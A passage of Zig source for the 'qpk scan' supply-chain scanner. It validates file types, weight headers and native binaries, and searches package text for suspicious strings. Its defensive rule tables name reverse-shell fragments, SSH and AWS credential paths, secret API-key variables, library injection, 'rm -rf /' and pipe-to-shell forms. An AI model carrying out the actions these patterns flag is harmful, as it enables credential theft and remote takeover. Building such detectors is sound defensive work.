//! Heuristic static supply-chain scanner for `quickpack` (`qpk scan`).
//!
//! Pattern and structural checks catch common obvious hazards before building, `dlopen`ing,
//! or running downloaded trees, but text-rule scanning is a heuristic only and cannot prove
//! safety against obfuscated or dynamic code (e.g. `importlib.import_module('sub'+'process')`).
//!
//! Recursively inspects `.quickpack/` (or any target directory/file) BEFORE building,
//! `dlopen`ing, or running any downloaded weights, kernels, backends, or scripts:
//! - Uses `lstat` / `fstatat(AT_SYMLINK_NOFOLLOW)` on top-level targets and every directory entry
//!   (never trusting `d_type` alone for `DT_UNKNOWN` / symlinks)
//! - Flags symlinks (`symlink-detected`) and special files (`unexpected-special-file`: FIFO,
//!   devices, sockets) without ever following or opening them
//! - Opens regular files with `O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC` and verifies `S_IFREG` via `fstat`
//! - Validates `.safetensors` and `.gguf` headers before skipping text scan (spoofed files emit
//!   HIGH `spoofed-weight-file` and are still fully text-scanned)
//! - Flags unsafe deserialization weight formats (`.pkl`, `.pickle`, `.pt`, `.pth`, `.ckpt`, `.joblib`)
//! - Flags unexpected Mach-O (32/64/Fat32/Fat64) / ELF / PE / ar / WebAssembly native binaries
//!   outside anchored store dirs. During post-build install scanning (`fetcher.scanPackage`), only
//!   what an approved build made and the package declares (for any package kind: `backend`, `kernel`,
//!   `model`, `lib`) is exempted from `unexpected-native-binary` (`fetcher.acceptedNativeFilesAlloc`):
//!   the entrypoint shared library, and the executables under `bin:`. Each must be a regular file whose
//!   header fits the install target (`MH_DYLIB` on macOS, `ET_DYN` with no `PT_INTERP` on Linux for the
//!   library). Pre-build downloaded
//!   sources, `--no-build` installs, symlinks (`symlink-detected`), all other native files
//!   (executables, `ar` archives, WebAssembly), missing declared outputs, and any additional native
//!   binary produced by the build's process group (which `tools.zig` tears down before `admitTree`
//!   and scanning) remain strictly blocked.
//! - Package mode (`ScanMode.package`) skips nothing. Project mode (`ScanMode.project`) skips only
//!   real root `.git` storage (`objects`, `logs`, `refs` under a `manifest.isGitMetadataSegment` dir)
//!   while text-scanning every hook and config (`hooks/*`, `config`, `config.worktree`,
//!   `modules/*/hooks/*`, `modules/*/config`, `worktrees/*/config`)
//!
//! The checks above are about what a file is, and only they refuse a package (HIGH). The word search
//! reads what stands in a file and never refuses one (#2377), because the same words also occur in
//! data: network exfiltration, credential harvesting, persistence/privilege escalation, obfuscation,
//! `DYLD_INSERT_LIBRARIES`, unsafe subprocess/build execution, and, in files that can run, Unicode
//! bidirectional control characters (U+061C, U+202A..U+202E, U+2066..U+2069).
//! - It reads every file to its end, except native binaries and weights with a valid header.
//! - A WARN finding is reported by an install. It is shown with its place if the file can run (script
//!   or source ending, build file, `#!`, executable bit), and else only counted. A NOTE finding is
//!   shown only by `qpk scan`, which lists everything.

const std = @import("std");
const fsopen = @import("fsopen");
const qsyaml = @import("qsyaml");
const declaration = @import("declaration.zig");
const manifest = @import("manifest.zig");
const binary_inspect = @import("binary_inspect.zig");
const process_scope = @import("process_scope.zig");

const Allocator = std.mem.Allocator;

pub const ScanMode = enum {
    /// Installed package tree: skips nothing.
    package,
    /// Project root: skips only real `.git` storage (`objects`, `logs`, `refs`) matched via
    /// `manifest.isGitMetadataSegment`, while text-scanning every hook and config.
    project,
};

pub const NativeTrust = struct {
    /// Exact real paths of verified wired store binaries (flat copies + their package sources).
    trusted_files: ?*const std.StringHashMapUnmanaged(void) = null,
    /// Real path of the project root when scanning in `.project` mode (trusts
    /// `<project_root>/zig-out/bin/*` and `<project_root>/zig-out/lib/*`).
    project_root: ?[]const u8 = null,
};

/// Real path of the scan target, looked up once. The walk opens every entry below it by name and
/// never follows a link, so the real path of an entry is this path plus the names walked.
/// A lookup per file is slow: for a relative path, macOS lists the parents of the current folder
/// each time (up to 38 ms per file).
const RealRoot = struct {
    /// Null when the target cannot be resolved: then no native binary is trusted.
    real: ?[]const u8,
    /// Length of the target in the paths that the walk reports.
    display_len: usize,

    fn pathAlloc(self: RealRoot, a: Allocator, display_path: []const u8) Allocator.Error!?[]u8 {
        const real = self.real orelse return null;
        const below = display_path[self.display_len..];
        const base = if (below.len > 0 and below[0] == '/') std.mem.trimEnd(u8, real, "/") else real;
        return try std.mem.concat(a, u8, &.{ base, below });
    }
};

pub const ScanError = error{
    TargetNotFound,
    UnreadableTarget,
    OutOfMemory,
};

pub const Severity = enum {
    /// A file check. Refuses the package.
    high,
    /// The word search. An install reports it and goes on.
    warning,
    /// The word search, for words that are common in honest code. Only `qpk scan` shows it.
    note,

    pub fn label(self: Severity) []const u8 {
        return switch (self) {
            .high => "HIGH",
            .warning => "WARN",
            .note => "NOTE",
        };
    }
};

pub const Finding = struct {
    severity: Severity,
    path: []u8,
    line: usize, // 0 for file-level findings
    rule: []const u8,
    detail: []u8,
    /// A warning in a file that can run. `writeWarnings` shows its place.
    listed: bool = false,

    pub fn deinit(self: *Finding, a: Allocator) void {
        a.free(self.path);
        a.free(self.detail);
    }
};

const BIDI_RULE = "trojan-bidi-unicode";
/// Places that `writeWarnings` shows for one package.
const MAX_SHOWN = 5;

pub const ScanReport = struct {
    allocator: Allocator,
    files_scanned: usize = 0,
    bytes_scanned: u64 = 0,
    high_count: usize = 0,
    warning_count: usize = 0,
    note_count: usize = 0,
    findings: std.ArrayListUnmanaged(Finding) = .empty,

    pub fn init(allocator: Allocator) ScanReport {
        return .{ .allocator = allocator };
    }

    pub fn deinit(self: *ScanReport) void {
        for (self.findings.items) |*f| f.deinit(self.allocator);
        self.findings.deinit(self.allocator);
    }

    pub fn addFinding(
        self: *ScanReport,
        severity: Severity,
        path: []const u8,
        line: usize,
        rule: []const u8,
        detail: []const u8,
    ) Allocator.Error!void {
        const p_dup = try self.allocator.dupe(u8, path);
        errdefer self.allocator.free(p_dup);
        const d_dup = try self.allocator.dupe(u8, detail);
        errdefer self.allocator.free(d_dup);
        try self.findings.append(self.allocator, .{
            .severity = severity,
            .path = p_dup,
            .line = line,
            .rule = rule,
            .detail = d_dup,
        });
        switch (severity) {
            .high => self.high_count += 1,
            .warning => self.warning_count += 1,
            .note => self.note_count += 1,
        }
    }

    /// The warnings as lines of the question before a build: at most `MAX_SHOWN` places in files that
    /// can run or that `build_command` names, then the number of the others. Hidden marks come first,
    /// because nobody can see them in the file. `root` is the folder that was scanned.
    pub fn writeWarnings(self: *const ScanReport, w: *std.Io.Writer, root: []const u8, build_command: []const u8) std.Io.Writer.Error!void {
        if (self.warning_count == 0) return;
        try w.print("\n  the word search found {d} place(s) to look at:", .{self.warning_count});
        var shown: usize = 0;
        for ([_]bool{ true, false }) |hidden_marks| {
            for (self.findings.items) |f| {
                if (shown == MAX_SHOWN) break;
                if (f.severity != .warning or std.mem.eql(u8, f.rule, BIDI_RULE) != hidden_marks) continue;
                if (!f.listed and std.mem.indexOf(u8, build_command, pathBasename(f.path)) == null) continue;
                const path = if (std.mem.startsWith(u8, f.path, root)) std.mem.trimStart(u8, f.path[root.len..], "/") else f.path;
                try w.print("\n    {f}:{d} ({s}): {s}", .{ manifest.ScreenText{ .text = path }, f.line, f.rule, f.detail });
                shown += 1;
            }
        }
        if (shown < self.warning_count) try w.print("\n    {d} more, not shown", .{self.warning_count - shown});
    }

    /// The one line about the warnings where no question shows them.
    pub fn printWarningCount(self: *const ScanReport, package: []const u8) void {
        if (self.warning_count == 0) return;
        std.debug.print("qpk: note: the word search found {d} place(s) to look at in '{s}' and refuses nothing; {f} lists them\n", .{
            self.warning_count, package, process_scope.here(&.{.{ .id = .scan }}),
        });
    }
};

const PatternRule = struct {
    needle: []const u8,
    severity: Severity,
    rule: []const u8,
    require_word_start: bool = false,
    require_word_end: bool = false,
    ignore_case: bool = true,
};

const TEXT_RULES = [_]PatternRule{
    // Network exfiltration / reverse shells (pipe-to-shell handled by `pipesToShell`)
    .{ .needle = "/dev/tcp/", .severity = .warning, .rule = "reverse-shell" },
    .{ .needle = "nc -e", .severity = .warning, .rule = "reverse-shell", .require_word_start = true },
    .{ .needle = "curl ", .severity = .note, .rule = "network-tool", .require_word_start = true },
    .{ .needle = "wget ", .severity = .note, .rule = "network-tool", .require_word_start = true },
    // Credential & secret harvesting
    .{ .needle = ".ssh/id_", .severity = .warning, .rule = "credential-access" },
    .{ .needle = ".aws/credentials", .severity = .warning, .rule = "credential-access" },
    .{ .needle = "AWS_SECRET_ACCESS_KEY", .severity = .warning, .rule = "secret-env" },
    .{ .needle = "OPENAI_API_KEY", .severity = .warning, .rule = "secret-env" },
    .{ .needle = "ANTHROPIC_API_KEY", .severity = .warning, .rule = "secret-env" },
    .{ .needle = declaration.GITHUB_TOKEN_VAR, .severity = .note, .rule = "secret-env" },
    .{ .needle = declaration.HF_TOKEN_VAR, .severity = .note, .rule = "secret-env" },
    .{ .needle = "find-generic-password", .severity = .warning, .rule = "keychain-access" },
    // Persistence & library injection
    .{ .needle = "DYLD_INSERT_LIBRARIES", .severity = .warning, .rule = "dylib-injection" },
    .{ .needle = "LD_PRELOAD", .severity = .warning, .rule = "so-injection" },
    .{ .needle = "launchctl load", .severity = .warning, .rule = "persistence" },
    .{ .needle = "crontab ", .severity = .warning, .rule = "persistence", .require_word_start = true },
    .{ .needle = "sudo ", .severity = .warning, .rule = "priv-escalation", .require_word_start = true },
    .{ .needle = "rm -rf /", .severity = .warning, .rule = "destructive-rm" },
    // Obfuscation / unsafe dynamic execution (`trust_remote_code = true` handled by `trustRemoteCodeAt`)
    .{ .needle = "base64 -d", .severity = .warning, .rule = "obfuscated-payload" },
    .{ .needle = "base64 --decode", .severity = .warning, .rule = "obfuscated-payload" },
    .{ .needle = "pickle.loads", .severity = .warning, .rule = "unsafe-pickle" },
    .{ .needle = "torch.load(", .severity = .warning, .rule = "unsafe-torch-load" },
    .{ .needle = "os.system(", .severity = .note, .rule = "shell-exec" },
    .{ .needle = "subprocess.Popen", .severity = .note, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.run", .severity = .note, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "subprocess.call", .severity = .note, .rule = "shell-exec", .require_word_end = true },
    .{ .needle = "addSystemCommand", .severity = .note, .rule = "build-exec", .require_word_start = true, .require_word_end = true },
    .{ .needle = "std.process.Child", .severity = .note, .rule = "process-spawn", .require_word_start = true, .require_word_end = true },
};

// Dynamic source evaluation builtins. Zig has no runtime `eval`/`exec`, so only these rules are
// skipped for `.zig` sources (where `fn eval(` and `p.eval()` are ordinary identifiers).
const DYNAMIC_CODE_RULES = [_]PatternRule{
    .{ .needle = "eval(", .severity = .note, .rule = "dynamic-eval", .require_word_start = true },
    .{ .needle = "exec(", .severity = .note, .rule = "dynamic-exec", .require_word_start = true },
};

const UNSAFE_WEIGHT_EXTS = [_][]const u8{
    ".pkl",
    ".pickle",
    ".pt",
    ".pth",
    ".ckpt",
    ".joblib",
};

/// Endings of files that something runs, compiles or follows.
const RUNNABLE_EXTS = [_][]const u8{
    ".sh",
    ".bash",
    ".zsh",
    ".py",
    ".js",
    ".ts",
    ".mjs",
    ".cjs",
    ".rb",
    ".pl",
    ".zig",
    ".zon",
    ".rs",
    ".c",
    ".h",
    ".cpp",
    ".cc",
    ".cxx",
    ".hpp",
    ".hh",
    ".hxx",
    ".m",
    ".mm",
    ".swift",
    ".metal",
    ".cmake",
    ".mk",
    ".toml",
    ".yaml",
    ".yml",
};

const MAX_SAFETENSORS_HDR_BYTES: u64 = 128 * 1024 * 1024; // 128 MiB max valid safetensors JSON header
const MIN_CHUNK_SIZE: usize = 4 * 1024;
const CHUNK_SIZE: usize = 256 * 1024;
/// Where a line is longer than the buffer, the next block repeats its last `CUT_OVERLAP` bytes.
/// Matches that start in the last `CUT_MARGIN` bytes of a block are left to the next one, so every
/// match is judged once, with `CUT_MARGIN` bytes on both sides.
const CUT_OVERLAP: usize = 1024;
const CUT_MARGIN: usize = CUT_OVERLAP / 2;
const MAX_SCAN_DEPTH: usize = 64;

pub fn isUnsafeWeightExt(path: []const u8) bool {
    for (UNSAFE_WEIGHT_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

/// A weight file by its ending. `checkFile` looks at its header.
pub fn isWeightFile(path: []const u8) bool {
    return std.ascii.endsWithIgnoreCase(path, ".gguf") or std.ascii.endsWithIgnoreCase(path, ".safetensors");
}

fn pathBasename(path: []const u8) []const u8 {
    return if (std.mem.lastIndexOfScalar(u8, path, '/')) |i| path[i + 1 ..] else path;
}

fn isCargoBuildScript(path: []const u8) bool {
    return std.ascii.eqlIgnoreCase(pathBasename(path), "build.rs");
}

fn isZigSource(path: []const u8) bool {
    return std.ascii.endsWithIgnoreCase(path, ".zig");
}

fn isCMakeFile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "CMakeLists.txt") or std.ascii.endsWithIgnoreCase(base, ".cmake");
}

fn isMakefile(path: []const u8) bool {
    const base = pathBasename(path);
    return std.ascii.eqlIgnoreCase(base, "Makefile") or
        std.ascii.eqlIgnoreCase(base, "GNUmakefile") or
        std.ascii.endsWithIgnoreCase(base, ".mk");
}

fn canRun(path: []const u8, first_bytes: []const u8, executable: bool) bool {
    if (executable or isBuildScript(path) or std.mem.startsWith(u8, first_bytes, "#!")) return true;
    for (RUNNABLE_EXTS) |ext| {
        if (std.ascii.endsWithIgnoreCase(path, ext)) return true;
    }
    return false;
}

fn hasDotDotSegment(path: []const u8) bool {
    var it = std.mem.splitScalar(u8, path, '/');
    while (it.next()) |seg| {
        if (std.mem.eql(u8, seg, "..")) return true;
    }
    return false;
}

/// True only when `file_real` is inside `<project_root>/zig-out/bin/` or `<project_root>/zig-out/lib/`.
fn isProjectBuildOutput(project_root: []const u8, file_real: []const u8) bool {
    if (project_root.len == 0 or file_real.len == 0) return false;
    if (hasDotDotSegment(file_real)) return false;
    const base = trimTrailingSlashes(project_root);
    const sub_rel = if (std.mem.eql(u8, base, "/")) blk: {
        if (file_real[0] != '/') return false;
        break :blk file_real[1..];
    } else blk: {
        if (file_real.len <= base.len + 1) return false;
        if (!std.mem.startsWith(u8, file_real, base) or file_real[base.len] != '/') return false;
        break :blk file_real[base.len + 1 ..];
    };
    return (std.mem.startsWith(u8, sub_rel, "zig-out/bin/") and sub_rel.len > "zig-out/bin/".len) or
        (std.mem.startsWith(u8, sub_rel, "zig-out/lib/") and sub_rel.len > "zig-out/lib/".len);
}

/// Native-binary trust comes only from a verified store wiring map or (in `.project` mode)
/// the project's own `<project_root>/zig-out/{bin,lib}/` build outputs.
pub fn isTrustedNativeBinary(mode: ScanMode, trust: NativeTrust, file_real: []const u8) bool {
    if (trust.trusted_files) |tf| {
        if (tf.contains(file_real)) return true;
    }
    if (mode == .project) {
        if (trust.project_root) |pr| {
            if (isProjectBuildOutput(pr, file_real)) return true;
        }
    }
    return false;
}

const MACHO_MAX_FAT_ARCHS = binary_inspect.MAX_FAT_ARCHES;
const ELF_MAX_PHNUM: u16 = 128;

pub const SharedLibFormat = manifest.SharedLibFormat;

/// Validates that `bytes` holds a genuine shared library for `format` (#1315) using the
/// single-owner Mach-O/Fat/ELF header walkers in `binary_inspect.zig`:
/// - `.macho`: thin Mach-O `MH_DYLIB` (32/64-bit) or universal Fat32/Fat64 where every arch slice
///   is an in-bounds `MH_DYLIB`.
/// - `.elf`: ELF32/ELF64 `ET_DYN` with no `PT_INTERP` program header (rejecting both `ET_EXEC`
///   and PIE `ET_DYN` executables).
pub fn isValidSharedLibraryBytes(bytes: []const u8, format: SharedLibFormat) bool {
    return switch (format) {
        .macho => binary_inspect.isValidMachoSharedLib(bytes, MACHO_MAX_FAT_ARCHS),
        .elf => binary_inspect.isValidElfSharedLib(bytes, ELF_MAX_PHNUM),
    };
}

/// Validate a GGUF file header: 4-byte magic `"GGUF"` and little-endian `u32` version `2` or `3`.
pub fn isValidGgufHeader(header: []const u8) bool {
    if (header.len < 8) return false;
    if (!std.mem.eql(u8, header[0..4], "GGUF")) return false;
    const version = std.mem.readInt(u32, header[4..8], .little);
    return version == 2 or version == 3;
}

/// Validate a safetensors file header: 8-byte little-endian `u64` header length `hdr_len`
/// with `2 <= hdr_len <= 128 MiB`, `8 + hdr_len <= file_size`, and leading JSON `'{'`.
pub fn isValidSafetensorsHeader(header: []const u8, file_size: u64) bool {
    if (header.len < 9 or file_size < 10) return false;
    const hdr_len = std.mem.readInt(u64, header[0..8], .little);
    if (hdr_len < 2 or hdr_len > MAX_SAFETENSORS_HDR_BYTES) return false;
    if (hdr_len > file_size - 8) return false;
    return header[8] == '{';
}

/// Detect UTF-8 encoded Unicode Trojan Source bidirectional control characters:
/// - U+061C (Arabic Letter Mark) = D8 9C
/// - U+202A..U+202E (LRE/RLE/PDF/LRO/RLO) = E2 80 AA..AE
/// - U+2066..U+2069 (LRI/RLI/FSI/PDI) = E2 81 A6..A9
pub fn hasBidiTrojanControl(bytes: []const u8) bool {
    return nextBidi(bytes, 0) != null;
}

const VEC = 64;
const Vec = @Vector(VEC, u8);

fn anyByte(v: Vec, byte: u8) bool {
    return @reduce(.Or, v == @as(Vec, @splat(byte)));
}

/// First bidirectional control character that starts at or after `start`.
fn nextBidi(bytes: []const u8, start: usize) ?usize {
    var i = start;
    while (i < bytes.len) {
        if (i + VEC <= bytes.len) {
            const v: Vec = bytes[i..][0..VEC].*;
            if (!anyByte(v, 0xD8) and !anyByte(v, 0xE2)) {
                i += VEC;
                continue;
            }
        }
        const end = @min(i + VEC, bytes.len);
        while (i < end) : (i += 1) {
            if (startsWithBidi(bytes[i..])) return i;
        }
    }
    return null;
}

fn startsWithBidi(b: []const u8) bool {
    if (b.len >= 2 and b[0] == 0xD8 and b[1] == 0x9C) return true;
    if (b.len < 3 or b[0] != 0xE2) return false;
    return (b[1] == 0x80 and b[2] >= 0xAA and b[2] <= 0xAE) or (b[1] == 0x81 and b[2] >= 0xA6 and b[2] <= 0xA9);
}

fn isIdentChar(c: u8) bool {
    return std.ascii.isAlphanumeric(c) or c == '_';
}

fn startsWithIgnoreCase(haystack: []const u8, needle: []const u8) bool {
    if (haystack.len < needle.len) return false;
    return std.ascii.eqlIgnoreCase(haystack[0..needle.len], needle);
}

fn indexOfPosIgnoreCase(haystack: []const u8, start_index: usize, needle: []const u8) ?usize {
    if (needle.len == 0) return start_index;
    if (start_index + needle.len > haystack.len) return null;
    const first_lo = std.ascii.toLower(needle[0]);
    var i = start_index;
    const limit = haystack.len - needle.len;
    while (i <= limit) : (i += 1) {
        if (std.ascii.toLower(haystack[i]) == first_lo and
            std.ascii.eqlIgnoreCase(haystack[i .. i + needle.len], needle))
        {
            return i;
        }
    }
    return null;
}

/// Detect shell-pipe execution such as `| sh`, `|sh`, `| /bin/sh`, `| bash`, `| zsh`,
/// `| /usr/bin/env bash` while ignoring logical OR `||` and identifier prefixes like `| shift`.
/// Takes the position of the bar.
fn pipesToShell(line: []const u8, bar: usize) bool {
    if (bar > 0 and line[bar - 1] == '|') return false;
    if (bar + 1 < line.len and line[bar + 1] == '|') return false;

    var j = bar + 1;
    while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
    if (j >= line.len) return false;

    var rem = line[j..];
    for ([_][]const u8{ "/usr/local/bin/", "/usr/bin/", "/bin/" }) |dir| {
        if (startsWithIgnoreCase(rem, dir)) {
            rem = rem[dir.len..];
            break;
        }
    }

    if (startsWithIgnoreCase(rem, "env") and rem.len > 3 and (rem[3] == ' ' or rem[3] == '\t')) {
        var k: usize = 3;
        while (k < rem.len and (rem[k] == ' ' or rem[k] == '\t')) : (k += 1) {}
        rem = rem[k..];
    }

    for ([_][]const u8{ "bash", "zsh", "sh" }) |sh| {
        if (!startsWithIgnoreCase(rem, sh)) continue;
        if (rem.len == sh.len) return true;
        const next = rem[sh.len];
        if (isIdentChar(next) or next == ',' or next == '.' or next == ':' or next == '[' or next == '(' or next == '=') continue;
        // Ignore Zig payload captures like `for (shapes) |sh| {` where `|sh|` has no piped command.
        if (next == '|') {
            const after_bar = rem[sh.len + 1 ..];
            if (after_bar.len == 0 or after_bar[0] == ' ' or after_bar[0] == '\t' or after_bar[0] == '{' or after_bar[0] == '\r') {
                continue;
            }
        }
        return true;
    }
    return false;
}

/// Detect `trust_remote_code=True` (with optional spaces around `=`, case-insensitive).
fn trustRemoteCodeAt(line: []const u8, from: usize, to: usize) ?usize {
    const key = TRUST_REMOTE_CODE;
    var pos: usize = from;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        if (idx >= to) return null;
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '=') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (startsWithIgnoreCase(line[j..], "true")) {
                const after = j + 4;
                if (after >= line.len or !isIdentChar(line[after])) return idx;
            }
        }
        pos = idx + 1;
    }
    return null;
}

fn ruleMatchesLine(line: []const u8, rule: PatternRule) bool {
    return ruleMatchAt(line, rule, 0, line.len) != null;
}

/// First match of `rule` that starts in `[from, to)`.
fn ruleMatchAt(line: []const u8, rule: PatternRule, from: usize, to: usize) ?usize {
    var pos: usize = from;
    while (if (rule.ignore_case)
        indexOfPosIgnoreCase(line, pos, rule.needle)
    else
        std.mem.indexOfPos(u8, line, pos, rule.needle)) |idx|
    {
        if (idx >= to) return null;
        const end = idx + rule.needle.len;
        const ok_start = !rule.require_word_start or (idx == 0 or !isIdentChar(line[idx - 1]));
        const ok_end = !rule.require_word_end or (end >= line.len or !isIdentChar(line[end]));
        if (ok_start and ok_end) return idx;
        pos = idx + 1;
    }
    return null;
}

const TRUST_REMOTE_CODE = "trust_remote_code";

/// Search for the lines that can match a rule of `scanLine`, many times faster than the rules
/// themselves. It may name a line that no rule matches, but never leaves out one that does: every
/// needle has at least 5 bytes, so one of its first four byte pairs starts at a multiple of 4.
const SUSPECT_STRIDE = 4;
const SuspectNeedle = struct { needle: []const u8 = "", offset: usize = 0 };
const SuspectTable = struct {
    /// Row in `needles` for a byte pair, folded with `| 0x20`; 0 for a pair that starts no needle.
    row: [1 << 16]u8,
    needles: [160][6]SuspectNeedle,
};

fn foldedPair(a: u8, b: u8) u16 {
    return @as(u16, a | 0x20) | (@as(u16, b | 0x20) << 8);
}

const SUSPECTS: SuspectTable = blk: {
    @setEvalBranchQuota(20_000);
    var t: SuspectTable = .{ .row = @splat(0), .needles = @splat(@splat(.{})) };
    var used: u8 = 0;
    for (TEXT_RULES ++ DYNAMIC_CODE_RULES ++ [_]PatternRule{.{ .needle = TRUST_REMOTE_CODE, .severity = .warning, .rule = "" }}) |rule| {
        if (rule.needle.len <= SUSPECT_STRIDE) @compileError("needle too short for the search: " ++ rule.needle);
        for (0..SUSPECT_STRIDE) |offset| {
            const pair = foldedPair(rule.needle[offset], rule.needle[offset + 1]);
            if (t.row[pair] == 0) {
                used += 1;
                t.row[pair] = used;
            }
            const row = &t.needles[t.row[pair]];
            var k: usize = 0;
            while (row[k].needle.len > 0) k += 1;
            row[k] = .{ .needle = rule.needle, .offset = offset };
        }
    }
    break :blk t;
};

/// First place at or after `start` where a rule of `scanLine` can match, or an earlier place in the
/// same line.
fn nextSuspect(b: []const u8, start: usize) ?usize {
    var i = start - start % SUSPECT_STRIDE;
    while (i + VEC < b.len) : (i += VEC) {
        const v: Vec = b[i..][0..VEC].*;
        const folded: [VEC]u8 = v | @as(Vec, @splat(0x20));
        var hit: u8 = 0;
        comptime var k = 0;
        inline while (k < VEC) : (k += SUSPECT_STRIDE) hit |= SUSPECTS.row[std.mem.readInt(u16, folded[k..][0..2], .little)];
        if (hit == 0 and !anyByte(v, '|')) continue;
        if (firstSuspectIn(b, i, i + VEC, start)) |p| return p;
    }
    return firstSuspectIn(b, i, b.len, start);
}

fn firstSuspectIn(b: []const u8, lo: usize, hi: usize, start: usize) ?usize {
    var first: ?usize = null;
    for (lo..hi) |i| {
        if (b[i] == '|' and i >= start and pipesToShell(b, i)) first = @min(first orelse i, i);
        if (i % SUSPECT_STRIDE != 0 or i + 1 == b.len) continue;
        const row = SUSPECTS.row[foldedPair(b[i], b[i + 1])];
        if (row == 0) continue;
        for (&SUSPECTS.needles[row]) |*s| {
            if (s.needle.len == 0) break;
            if (i < start + s.offset) continue;
            const at = i - s.offset;
            if (startsWithIgnoreCase(b[at..], s.needle)) first = @min(first orelse at, at);
        }
    }
    return first;
}

/// Detect suspicious `Command::new(...)` shell/network invocations inside Cargo `build.rs`.
fn matchesCargoHostileCommand(line: []const u8) bool {
    const key = "Command::new";
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, key)) |idx| {
        var j = idx + key.len;
        while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
        if (j < line.len and line[j] == '(') {
            j += 1;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (j < line.len and line[j] == '"') {
                const start = j + 1;
                if (std.mem.indexOfScalarPos(u8, line, start, '"')) |end| {
                    const prog = pathBasename(line[start..end]);
                    const hostile_progs = [_][]const u8{
                        "sh", "bash", "zsh", "curl", "wget", "nc", "ncat", "python", "python3", "perl", "powershell", "cmd",
                    };
                    for (hostile_progs) |hp| {
                        if (std.ascii.eqlIgnoreCase(prog, hp)) return true;
                    }
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `file(DOWNLOAD ...)` inside CMakeLists.txt / *.cmake.
fn matchesCmakeFileDownload(line: []const u8) bool {
    var pos: usize = 0;
    while (indexOfPosIgnoreCase(line, pos, "file")) |idx| {
        const ok_start = idx == 0 or !isIdentChar(line[idx - 1]);
        if (ok_start) {
            var j = idx + 4;
            while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
            if (j < line.len and line[j] == '(') {
                j += 1;
                while (j < line.len and (line[j] == ' ' or line[j] == '\t')) : (j += 1) {}
                if (startsWithIgnoreCase(line[j..], "DOWNLOAD")) {
                    const after = j + "DOWNLOAD".len;
                    if (after >= line.len or !isIdentChar(line[after])) return true;
                }
            }
        }
        pos = idx + 1;
    }
    return false;
}

/// Detect `execute_process(... curl/wget/sh ...)` or `COMMAND <curl|wget|sh|bash|...>` in CMake files.
fn matchesCmakeHostileCommand(line: []const u8) bool {
    const has_exec = indexOfPosIgnoreCase(line, 0, "execute_process") != null;
    const has_cmd = ruleMatchesLine(line, .{ .needle = "COMMAND", .severity = .warning, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true });
    if (!has_exec and !has_cmd) return false;

    const hostile_tokens = [_][]const u8{
        "curl", "wget", "/bin/sh", "/bin/bash", "bash", "zsh", "ncat", "python", "python3", "perl", "base64",
    };
    for (hostile_tokens) |tok| {
        if (ruleMatchesLine(line, .{ .needle = tok, .severity = .warning, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = true })) {
            return true;
        }
    }
    // Match standalone `sh` token after `COMMAND` or inside `execute_process(...)`.
    if (ruleMatchesLine(line, .{ .needle = "sh", .severity = .warning, .rule = "cmake-hostile-command", .require_word_start = true, .require_word_end = true, .ignore_case = false })) {
        return true;
    }
    return false;
}

fn isBuildScript(path: []const u8) bool {
    return isCargoBuildScript(path) or isCMakeFile(path) or isMakefile(path);
}

fn scanBuildScriptLine(scan: *FileScan, l: Line) !void {
    const path = scan.path;
    const line = l.text;
    if (isCargoBuildScript(path)) {
        if (matchesCargoHostileCommand(line)) {
            try scan.hit(.warning, "cargo-build-shell", l, 0);
        }
        const cargo_high_rules = [_]PatternRule{
            .{ .needle = "std::net::", .severity = .warning, .rule = "cargo-build-network" },
            .{ .needle = "TcpStream", .severity = .warning, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "UdpSocket", .severity = .warning, .rule = "cargo-build-network", .require_word_start = true, .require_word_end = true },
            .{ .needle = "reqwest::", .severity = .warning, .rule = "cargo-build-network" },
            .{ .needle = "ureq::", .severity = .warning, .rule = "cargo-build-network" },
            .{ .needle = "env::vars(", .severity = .warning, .rule = "cargo-build-env-exfil" },
            .{ .needle = "env::vars_os(", .severity = .warning, .rule = "cargo-build-env-exfil" },
        };
        for (cargo_high_rules) |rule| {
            if (ruleMatchesLine(line, rule)) try scan.hit(rule.severity, rule.rule, l, 0);
        }
        if (ruleMatchesLine(line, .{ .needle = "Command::new(", .severity = .note, .rule = "cargo-build-exec" }) or
            ruleMatchesLine(line, .{ .needle = "std::process::Command", .severity = .note, .rule = "cargo-build-exec" }))
        {
            try scan.hit(.note, "cargo-build-exec", l, 0);
        }
    } else if (isCMakeFile(path)) {
        if (matchesCmakeFileDownload(line)) {
            try scan.hit(.warning, "cmake-download", l, 0);
        }
        if (matchesCmakeHostileCommand(line)) {
            try scan.hit(.warning, "cmake-hostile-command", l, 0);
        } else if (indexOfPosIgnoreCase(line, 0, "execute_process") != null) {
            try scan.hit(.note, "cmake-execute-process", l, 0);
        }
    } else if (isMakefile(path)) {
        const mk_rules = [_]PatternRule{
            .{ .needle = "curl ", .severity = .warning, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "wget ", .severity = .warning, .rule = "makefile-network-fetch", .require_word_start = true },
            .{ .needle = "bash -c", .severity = .warning, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/bash -c", .severity = .warning, .rule = "makefile-shell-exec" },
            .{ .needle = "sh -c", .severity = .warning, .rule = "makefile-shell-exec", .require_word_start = true },
            .{ .needle = "/bin/sh -c", .severity = .warning, .rule = "makefile-shell-exec" },
            .{ .needle = "zsh -c", .severity = .warning, .rule = "makefile-shell-exec", .require_word_start = true },
        };
        for (mk_rules) |rule| {
